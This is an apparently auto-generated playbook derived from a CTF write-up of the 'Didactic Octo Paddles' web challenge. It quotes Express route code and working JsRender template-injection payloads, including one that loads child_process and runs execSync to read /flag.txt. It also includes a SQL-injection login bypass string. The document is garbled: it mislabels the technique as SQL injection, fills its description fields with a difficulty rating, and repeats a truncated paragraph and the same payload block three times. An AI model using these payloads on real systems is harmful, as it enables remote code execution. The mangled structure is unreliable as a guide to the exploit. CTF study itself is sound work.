# Didactic Octo Paddles

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-988F66358321FA46`
> Repository: siunam321/CTF-Writeups
> Original path: Cyber-Apocalypse-2023/Web/Didactic-Octo-Paddles/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Cyber-Apocalypse-2023/Web/Didactic-Octo-Paddles/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Cyber Apocalypse 2023
**Difficulty:** 

## Description

Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Concept

Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Objective

Reproduce the documented solution for Didactic Octo Paddles and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)

## Tools

burpsuite, strings, file

## Phases

### enumeration: Enumeration

Home page: In here, we see there's a login page. Whenever I deal with a login page, I always try SQL injection to bypass the authentication, like simple ' OR 1=1-- -: Nope. Let's read the source code After poking around at the source code, we can register an account: (/routes/index.js) If we send a GET request to /register, it renders the register page. If we send a POST request with username and password data, it'll create a new account. Also, there's a /admin route: This route will render admi

```bash
┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Web/Didactic-Octo-Paddles)-[2023.03.19|15:14:19(HKT)]
└> file web_didactic_octo_paddle.zip
web_didactic_octo_paddle.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥earth]-(~/ctf/Cyber-Apocalypse-2023/Web/Didactic-Octo-Paddles)-[2023.03.19|15:14:20(HKT)]
└> unzip web_didactic_octo_paddle.zip
Archive:  web_didactic_octo_paddle.zip
   creating: web_didactic_octo_paddle/
   creating: web_didactic_octo_paddle/config/
  inflating: web_didactic_octo_paddle/config/supervisord.conf
  inflating: web_didactic_octo_paddle/Dockerfile
 extracting: web_didactic_octo_paddle/flag.txt
  inflating: web_didactic_octo_paddle/build_docker.sh
   creating: web_didactic_octo_paddle/challenge/
   creating: web_didactic_octo_paddle/challenge/middleware/
  inflating: web_didactic_octo_paddle/challenge/middleware/AuthMiddleware.js
  inflating: web_didactic_octo_paddle/challenge/middleware/AdminMiddleware.js
  inflating: web_didactic_octo_paddle/challenge/index.js
   creating: web_didactic_octo_paddle/challenge/utils/
  inflating: web_didactic_octo_paddle/challenge/utils/database.js
  inflating: web_didactic_octo_paddle/challenge/utils/authorization.js
  inflating: web_didactic_octo_paddle/challenge/package.json
   creating: web_didactic_octo_paddle/challenge/static/
   creating: web_didactic_octo_paddle/challenge/static/css/
  inflating: web_didactic_octo_paddle/challenge/static/css/main.css
   creating: web_didactic_octo_paddle/challenge/static/images/
  inflating: web_didactic_octo_paddle/challenge/static/images/Parasite Punisher.png
  inflating: web_didactic_octo_paddle/challenge/static/images/Octo Alien Annihilator.png
  inflating: web_didactic_octo_paddle/challenge/static/images/Didactic Alien Destroyer.png
  inflating: web_didactic_octo_paddle/challenge/static/images/River Rescuer.png
  inflating: web_didactic_octo_paddle/challenge/static/images/favicon.png
  inflating: web_didactic_octo_paddle/challenge/static/images/Relic Retriever Joker.png
  inflating: web_didactic_octo_paddle/challenge/static/images/Hack and Slash.png
   creating: web_didactic_octo_paddle/challenge/static/js/
  inflating: web_didactic_octo_paddle/challenge/static/js/register.js
  inflating: web_didactic_octo_paddle/challenge/static/js/main.js
  inflating: web_didactic_octo_paddle/challenge/static/js/login.js
   creating: web_didactic_octo_paddle/challenge/views/
  inflating: web_didactic_octo_paddle/challenge/views/login.jsrender
  inflating: web_didactic_octo_paddle/challenge/views/index.jsrender
  inflating: web_didactic_octo_paddle/challenge/views/cart.jsrender
  inflating: web_didactic_octo_paddle/challenge/views/register.jsrender
  inflating: web_didactic_octo_paddle/challenge/views/admin.jsrender
   creating: web_didactic_octo_paddle/challenge/routes/
  inflating: web_didactic_octo_paddle/challenge/routes/index.js
```

**Expected:** [...]

  
    Active Users
    
      {{for users.split(',')}}
        
          {{>}}
        
      {{/for}}
    
  

[...]
...
{{:%22test%22.toString.constructor.call({},"alert('xss')")}}
...
{{:%22test%22.toString.constructor.call({},%22alert(%27xss%27)%22)()}}
...
{{:"pwnd".toString.constructor.call({},"return global.process.mainModule.constructor._load('child_process').execSync('cat /flag.txt').toString()")()}}

### enumeration: Enumeration (command 2)

Home page: In here, we see there's a login page. Whenever I deal with a login page, I always try SQL injection to bypass the authentication, like simple ' OR 1=1-- -: Nope. Let's read the source code After poking around at the source code, we can register an account: (/routes/index.js) If we send a GET request to /register, it renders the register page. If we send a POST request with username and password data, it'll create a new account. Also, there's a /admin route: This route will render admi

```js
router.get("/register", async (req, res) => {
    res.render("register");
});

router.post("/register", async (req, res) => {
    try {
        const username = req.body.username;
        const password = <REDACTED_SECRET>;

        if (!username || !password) {
            return res
                .status(400)
                .send(response("Username and password are required"));
        }

        const existingUser = await db.Users.findOne({
            where: { username: username },
        });
        if (existingUser) {
            return res
                .status(400)
                .send(response("Username already exists"));
        }

        await db.Users.create({
            username: username,
            password: <REDACTED_SECRET>,
        }).then(() => {
            res.send(response("User registered succesfully"));
        });
    } catch (error) {
        console.error(error);
        res.status(500).send({
            error: "Something went wrong!",
        });
    }
});
```

**Expected:** [...]

  
    Active Users
    
      {{for users.split(',')}}
        
          {{>}}
        
      {{/for}}
    
  

[...]
...
{{:%22test%22.toString.constructor.call({},"alert('xss')")}}
...
{{:%22test%22.toString.constructor.call({},%22alert(%27xss%27)%22)()}}
...
{{:"pwnd".toString.constructor.call({},"return global.process.mainModule.constructor._load('child_process').execSync('cat /flag.txt').toString()")()}}

### enumeration: Enumeration (command 3)

Home page: In here, we see there's a login page. Whenever I deal with a login page, I always try SQL injection to bypass the authentication, like simple ' OR 1=1-- -: Nope. Let's read the source code After poking around at the source code, we can register an account: (/routes/index.js) If we send a GET request to /register, it renders the register page. If we send a POST request with username and password data, it'll create a new account. Also, there's a /admin route: This route will render admi

```js
router.get("/admin", AdminMiddleware, async (req, res) => {
    try {
        const users = await db.Users.findAll();
        const usernames = users.map((user) => user.username);

        res.render("admin", {
            users: jsrender.templates(`${usernames}`).render(),
        });
    } catch (error) {
        console.error(error);
        res.status(500).send("Something went wrong!");
    }
});
```

**Expected:** [...]

  
    Active Users
    
      {{for users.split(',')}}
        
          {{>}}
        
      {{/for}}
    
  

[...]
...
{{:%22test%22.toString.constructor.call({},"alert('xss')")}}
...
{{:%22test%22.toString.constructor.call({},%22alert(%27xss%27)%22)()}}
...
{{:"pwnd".toString.constructor.call({},"return global.process.mainModule.constructor._load('child_process').execSync('cat /flag.txt').toString()")()}}

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Cyber-Apocalypse-2023/Web/Didactic-Octo-Paddles/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Cyber-Apocalypse-2023/Web/Didactic-Octo-Paddles/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
